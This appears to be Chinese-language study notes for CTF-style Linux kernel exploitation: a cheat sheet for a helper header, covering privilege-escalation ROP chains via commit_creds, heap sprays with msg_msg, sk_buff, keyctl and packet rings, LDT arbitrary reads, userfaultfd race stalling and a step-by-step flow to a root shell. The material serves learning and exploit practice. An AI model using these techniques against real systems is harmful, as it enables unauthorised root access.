# Kernel H Exp 速查表

> 来源：`/home/pwnuser/pwn_tools/kernelpwn/include/kernel.h`
>
> 用途：写 kernel pwn `exp.c` 时快速查 `kernel.h` 里已有的工具函数、全局变量、结构体和常见调用顺序。

## 编译方式

```bash
gcc -masm=intel -no-pie -static -O2 -Wall -o exp exp.c -lelf
```

如果没有用到 ELF 符号解析相关函数，理论上可以不链接 `-lelf`；但 `kernel.h` 直接包含了 `libelf/gelf`，环境里最好安装：

```bash
sudo apt install libelf-dev
```

## 最小 Exp 骨架

```c
#include "kernel.h"

int main(void) {
    bind_core(0);
    save_status();

    // 可选：如果需要从 vmlinux 或 /tmp/kallsyms 取符号
    // elf_symbol_init("./vmlinux");
    // size_t commit_creds = elf_find_symbol("commit_creds") + kernel_offset;
    // size_t prepare_kernel_cred = elf_find_symbol("prepare_kernel_cred") + kernel_offset;

    // 1. 打开 vuln 设备
    // 2. 触发 leak，计算 kernel_offset / heap addr / canary 等
    // 3. heap spray / fake object / ROP
    // 4. 触发劫持控制流
    // 5. 从内核返回用户态后执行 get_root_shell()

    return 0;
}
```

## 常用全局变量

| 名称 | 默认值/含义 | 写 exp 时怎么用 |
|---|---:|---|
| `kernel_base` | `0xffffffff81000000` | 静态 vmlinux 基址，KASLR 关闭时常用 |
| `kernel_offset` | `0` | KASLR 偏移，通常为 `leak - static_addr` |
| `page_offset_base` | `0xffff888000000000` | direct map 起始地址，KASLR/5-level paging 下可能变 |
| `vmemmap_base` | `0xffffea0000000000` | `struct page` 虚拟映射起始地址 |
| `init_task` | 未初始化 | 遍历 task list 时填入 |
| `init_nsproxy` | 未初始化 | namespace 修复/伪造时填入 |
| `init_cred` | 未初始化 | cred 替换提权时填入 |
| `user_cs/user_ss/user_sp/user_rflags` | `save_status()` 填充 | 构造 `iretq` 返回用户态栈帧 |

## 日志和退出

| API | 作用 |
|---|---|
| `log_error(fmt, ...)` | 红色错误日志，不退出 |
| `log_info(fmt, ...)` | 蓝色信息日志 |
| `log_success(fmt, ...)` | 绿色成功日志 |
| `log_protection(name, enabled)` | 打印保护开关状态 |
| `err_exit(fmt, ...)` | 打印 fatal 信息，sleep 5 秒后 `exit(EXIT_FAILURE)` |

## 基础辅助函数

| API | 原型 | 用法 |
|---|---|---|
| `save_status` | `void save_status(void)` | 进入内核前保存用户态 `cs/ss/rsp/rflags`，ROP 返回用户态必备 |
| `bind_core` | `void bind_core(int core)` | 绑定 CPU，race/UAF 稳定性常用 |
| `get_root_shell` | `void get_root_shell(void)` | 提权后检查 `getuid()==0` 并执行 `/bin/sh` |
| `get_root_privilige` | `void get_root_privilige(size_t prepare_kernel_cred, size_t commit_creds)` | ret2usr 场景直接执行 `commit_creds(prepare_kernel_cred(NULL))` |
| `unshare_setup` | `void unshare_setup(void)` | 创建 user/mount/net namespace，常给 spray 子进程用 |
| `direct_map_addr_to_page_addr` | `size_t direct_map_addr_to_page_addr(size_t direct_map_addr)` | direct map 地址转 `struct page` 地址，依赖 `page_offset_base/vmemmap_base` 正确 |

## 典型 Iretq 返回栈

```c
size_t rop[] = {
    pop_rdi_ret,
    0,
    prepare_kernel_cred,
    commit_creds,
    swapgs_restore_regs_and_return_to_usermode,
    0, 0,
    (size_t)get_root_shell,
    user_cs,
    user_rflags,
    user_sp,
    user_ss,
};
```

具体 gadget 名称随内核而变。`save_status()` 必须在触发漏洞前调用。

## PGV Page Spray

基于 `AF_PACKET + PACKET_TX_RING`，适合页级对象喷射。

| 名称 | 说明 |
|---|---|
| `PGV_PAGE_NUM` | 最多管理 1000 组 spray |
| `struct pgv_page_request` | 父子进程传递 spray 指令 |
| `CMD_ALLOC_PAGE` | 分配页 |
| `CMD_FREE_PAGE` | 释放页 |
| `CMD_EXIT` | 退出 spray 子进程 |
| `prepare_pgv_system()` | 父进程调用，创建 pipe + fork spray 子进程 |
| `alloc_page(idx, size, nr)` | 父进程发请求，让子进程分配页 |
| `free_page(idx)` | 父进程发请求，让子进程释放某组页 |
| `create_socket_and_alloc_pages(size, nr)` | 子进程内部实际创建 `AF_PACKET` socket 并 `setsockopt(PACKET_TX_RING)` |

典型顺序：

```c
prepare_pgv_system();
alloc_page(0, 0x1000, 16);
alloc_page(1, 0x4000, 8);
free_page(0);
```

注意：`size` 建议页对齐；`idx` 范围是 `[0, PGV_PAGE_NUM)`。

## keyctl 辅助

用于 `user_key_payload` 相关 spray、UAF、读写原语构造。

| API | 原型 | 作用 |
|---|---|---|
| `key_alloc` | `int key_alloc(char *description, void *payload, size_t plen)` | `add_key("user", ...)` 新建 key |
| `key_update` | `int key_update(int keyid, void *payload, size_t plen)` | 更新 key payload |
| `key_read` | `int key_read(int keyid, void *buffer, size_t buflen)` | 读取 key payload |
| `key_revoke` | `int key_revoke(int keyid)` | revoke key |
| `key_unlink` | `int key_unlink(int keyid)` | 从当前 process keyring unlink |

常见用途：大量 `key_alloc()` spray；UAF 后 `key_read()` 泄露；`key_update()` 写入伪造数据。

## sk_buff Spray

| 名称 | 值/原型 | 说明 |
|---|---|---|
| `SOCKET_NUM` | `8` | socketpair 数量 |
| `SK_BUFF_NUM` | `128` | 每个 socketpair 写入包数量 |
| `init_socket_array` | `int init_socket_array(int sk_socket[SOCKET_NUM][2])` | 初始化 `AF_UNIX` socketpair 数组 |
| `spray_sk_buff` | `int spray_sk_buff(int sk_socket[SOCKET_NUM][2], void *buf, size_t size)` | 向 socket 写入数据触发 sk_buff 分配 |
| `free_sk_buff` | `int free_sk_buff(int sk_socket[SOCKET_NUM][2], void *buf, size_t size)` | 读出数据释放 sk_buff |

典型顺序：

```c
int sk_socket[SOCKET_NUM][2];
char payload[0x400];
char tmp[0x400];

init_socket_array(sk_socket);
memset(payload, 'A', sizeof(payload));
spray_sk_buff(sk_socket, payload, sizeof(payload));
free_sk_buff(sk_socket, tmp, sizeof(tmp));
```

注意：每个 `sk_buff` 尾部有约 `320` 字节 `skb_shared_info`，计算可控区域时要扣掉。

## msg_msg 辅助

适合 kernel heap spray、UAF 对象替换、信息泄露和 fake `msg_msg`。

### 结构体

```c
struct msg_msg {
    struct list_head m_list;
    uint64_t m_type;
    uint64_t m_ts;
    uint64_t next;
    uint64_t security;
};

struct msg_msgseg {
    uint64_t next;
};
```

用户态发送消息时仍使用 `struct msgbuf { long mtype; char mtext[0]; }` 的布局。

### API

| API | 原型 | 作用 |
|---|---|---|
| `get_msg_queue` | `int get_msg_queue(void)` | `msgget(IPC_PRIVATE, 0666 | IPC_CREAT)` |
| `write_msg` | `ssize_t write_msg(int msqid, void *msgp, size_t msgsz, long msgtyp)` | 发送消息，会自动设置 `mtype` |
| `read_msg` | `ssize_t read_msg(int msqid, void *msgp, size_t msgsz, long msgtyp)` | 接收并删除消息 |
| `peek_msg` | `ssize_t peek_msg(int msqid, void *msgp, size_t msgsz, long msgtyp)` | `MSG_COPY | IPC_NOWAIT | MSG_NOERROR` 复制消息，不删除 |
| `build_msg` | `void build_msg(struct msg_msg *msg, uint64_t next, uint64_t prev, uint64_t type, uint64_t ts, uint64_t seg, uint64_t security)` | 构造 fake `msg_msg` 头 |

典型 spray：

```c
int qid = get_msg_queue();
struct msgbuf *msg = malloc(sizeof(long) + 0x400);
memset(msg->mtext, 'A', 0x400);
write_msg(qid, msg, 0x400, 1);
peek_msg(qid, msg, 0x400, 0);
read_msg(qid, msg, 0x400, 1);
```

## LDT 任意读相关

用于 `ldt_struct` 利用链，核心思想是改 `ldt->entries` 指向目标内核地址，再用 `modify_ldt` 读取。

| API | 原型 | 作用 |
|---|---|---|
| `init_desc` | `static inline void init_desc(struct user_desc *desc)` | 初始化 `user_desc` |
| `ldt_guessing_direct_mapping_area` | `size_t ldt_guessing_direct_mapping_area(void *(*cracker)(void *), void *cracker_args, void *(*modifier)(void *, size_t), void *modifier_args, uint64_t brute_size)` | 暴力猜 `page_offset_base` |
| `ldt_arbitrary_read` | `void ldt_arbitrary_read(void *(*modifier)(void *, size_t), void *modifier_args, size_t addr, char *res_buf)` | 从指定内核地址读 `0x8000` 字节 |
| `ldt_seeking_memory` | `size_t ldt_seeking_memory(void *(*modifier)(void *, size_t), void *modifier_args, uint64_t page_offset_base, size_t (*finder)(void *, char *), void *finder_args)` | 从 direct map 开始扫描内存找目标 |

需要你自己提供两个回调：

| 回调 | 作用 |
|---|---|
| `ldt_cracker(void *args)` | 让目标 `ldt_struct` 变得可修改 |
| `ldt_modifier(void *args, size_t addr)` | 把 `ldt_struct->entries` 改到 `addr` |

## userfaultfd 卡线程

用于 race/UAF 场景中卡住 copy_from_user/copy_to_user 的缺页路径。

| API | 原型 | 作用 |
|---|---|---|
| `register_userfaultfd` | `void register_userfaultfd(pthread_t *monitor_thread, void *addr, unsigned long len, void *(*handler)(void *))` | 注册缺页监控并创建 handler 线程 |
| `uffd_handler_for_stucking_thread` | `void *uffd_handler_for_stucking_thread(void *args)` | 触发 pagefault 后长时间 sleep，模拟卡住线程 |
| `register_userfaultfd_for_thread_stucking` | `void register_userfaultfd_for_thread_stucking(pthread_t *monitor_thread, void *buf, unsigned long len)` | 封装版，直接注册默认卡死 handler |

典型用法：

```c
pthread_t monitor;
void *buf = mmap(NULL, 0x1000, PROT_READ | PROT_WRITE,
                 MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);

register_userfaultfd_for_thread_stucking(&monitor, buf, 0x1000);

// 把 buf 传给 ioctl/read/write，让内核访问时触发 page fault 并卡住
```

注意：现代内核可能限制 unprivileged userfaultfd，需要看 `/proc/sys/vm/unprivileged_userfaultfd` 或题目配置。

## 常见内核结构体

| 结构体 | 用途 |
|---|---|
| `struct list_head` | 双向链表，`next/prev` 都是 `uint64_t` |
| `struct seq_file` | seq_file 劫持、泄露、伪造时参考布局 |
| `struct seq_operations` | 常见控制流劫持目标，函数指针 `start/stop/next/show` |
| `struct tty_operations` | tty 劫持时参考函数指针表布局 |
| `struct pipe_buffer` | Dirty Pipe / pipe_buffer 劫持相关 |
| `struct pipe_buf_operations` | pipe ops 函数指针表，`release/confirm/try_steal/get` |

## kallsyms 符号表

适合题目允许提供 `/tmp/kallsyms` 或你能提前导出符号表的场景。

| API | 原型 | 作用 |
|---|---|---|
| `kallsyms_init` | `void kallsyms_init(const char *filePath)` | 解析符号文件，构建哈希表 |
| `kallsyms_find` | `size_t kallsyms_find(const char *funName)` | 查符号地址 |
| `kallsyms_insert` | `void kallsyms_insert(const char *name, size_t address)` | 手动插入符号 |
| `kallsyms_hash` | `unsigned long kallsyms_hash(const char *name)` | 内部哈希函数 |

例子：

```c
kallsyms_init("/tmp/kallsyms");
size_t commit_creds = kallsyms_find("commit_creds");
size_t prepare_kernel_cred = kallsyms_find("prepare_kernel_cred");
```

## ELF 符号解析

适合从 `vmlinux` 解析静态符号，再加 `kernel_offset`。

| API | 原型 | 作用 |
|---|---|---|
| `elf_symbol_init` | `void elf_symbol_init(const char *elf_path)` | 打开 ELF，加载 `SHT_SYMTAB/SHT_DYNSYM` |
| `elf_find_symbol` | `size_t elf_find_symbol(const char *symbol_name)` | 查符号 `st_value` |
| `elf_symbol_print` | `void elf_symbol_print(void)` | 打印 ELF 信息和粗略保护状态 |
| `elf_symbol_cleanup` | `void elf_symbol_cleanup(void)` | 释放 ELF 状态 |

例子：

```c
elf_symbol_init("./vmlinux");
size_t commit_creds = elf_find_symbol("commit_creds") + kernel_offset;
size_t prepare_kernel_cred = elf_find_symbol("prepare_kernel_cred") + kernel_offset;
elf_symbol_cleanup();
```

## 按漏洞场景选工具

| 场景 | 优先看这些函数/结构 |
|---|---|
| ret2usr / 基础提权 | `save_status`, `get_root_privilige`, `get_root_shell` |
| kernel ROP 返回用户态 | `save_status`, `user_cs/user_ss/user_sp/user_rflags` |
| 页级 heap spray | `prepare_pgv_system`, `alloc_page`, `free_page` |
| kmalloc 小对象 spray | `spray_sk_buff`, `free_sk_buff`, `key_alloc`, `write_msg` |
| UAF 对象替换 | `msg_msg`, `sk_buff`, `keyctl`, `pipe_buffer` |
| 信息泄露 | `peek_msg`, `key_read`, `ldt_arbitrary_read` |
| direct map / struct page | `direct_map_addr_to_page_addr`, `page_offset_base`, `vmemmap_base` |
| race 卡线程 | `register_userfaultfd_for_thread_stucking` |
| vmlinux 取符号 | `elf_symbol_init`, `elf_find_symbol` |
| kallsyms 取符号 | `kallsyms_init`, `kallsyms_find` |

## 常见踩坑

| 坑 | 说明 |
|---|---|
| 函数名拼写 | `get_root_privilige` 原文件拼写是 `privilige`，不是 `privilege` |
| `kernel.h` 里有全局变量和函数定义 | 多个 `.c` 同时 include 会重复定义；写单文件 exp 最合适 |
| `kernel_offset` 不会自动算 | 需要你用 leak 或符号差自己填 |
| `page_offset_base/vmemmap_base` 不是永远固定 | 受内核版本、KASLR、5-level paging 影响 |
| `MSG_COPY` 可能失败 | 可能需要权限或内核配置支持 |
| `userfaultfd` 可能被限制 | 新内核常禁用非特权 userfaultfd |
| `sk_buff` 可控大小要扣尾部 | 尾部 `skb_shared_info` 约 320 字节 |
| `prepare_pgv_system` 会 fork | 父子进程逻辑要分清；spray 在 namespace 子进程执行 |
| ELF 解析需要 `-lelf` | 编译时报 `elf_*`/`gelf_*` undefined 就加 `-lelf` |
| 静态编译体积大 | kernel 题常用 `-static`，但 rootfs 空间不足时要注意 |

## 记忆版调用流程

1. `bind_core(0)` 固定 CPU。
2. `save_status()` 保存用户态返回上下文。
3. 初始化符号：`elf_symbol_init("./vmlinux")` 或 `kallsyms_init("/tmp/kallsyms")`。
4. 泄露地址，计算 `kernel_offset`、heap 地址、direct map 地址等。
5. 选择 spray：`msg_msg` / `sk_buff` / `keyctl` / `pgv page`。
6. 构造 fake object 或 ROP chain。
7. 触发漏洞劫持控制流。
8. kernel 态执行提权，或覆盖 `modprobe_path/cred/ops`。
9. `iretq` / `swapgs_restore_regs_and_return_to_usermode` 回到 `get_root_shell()`。

## 相关链接

- [[Kernel Pwn Test 环境调试笔记]]
- [[ko模块代码分析]]
- [[第二阶段学习路线 - Kernel pwn + 真实漏洞利用]]
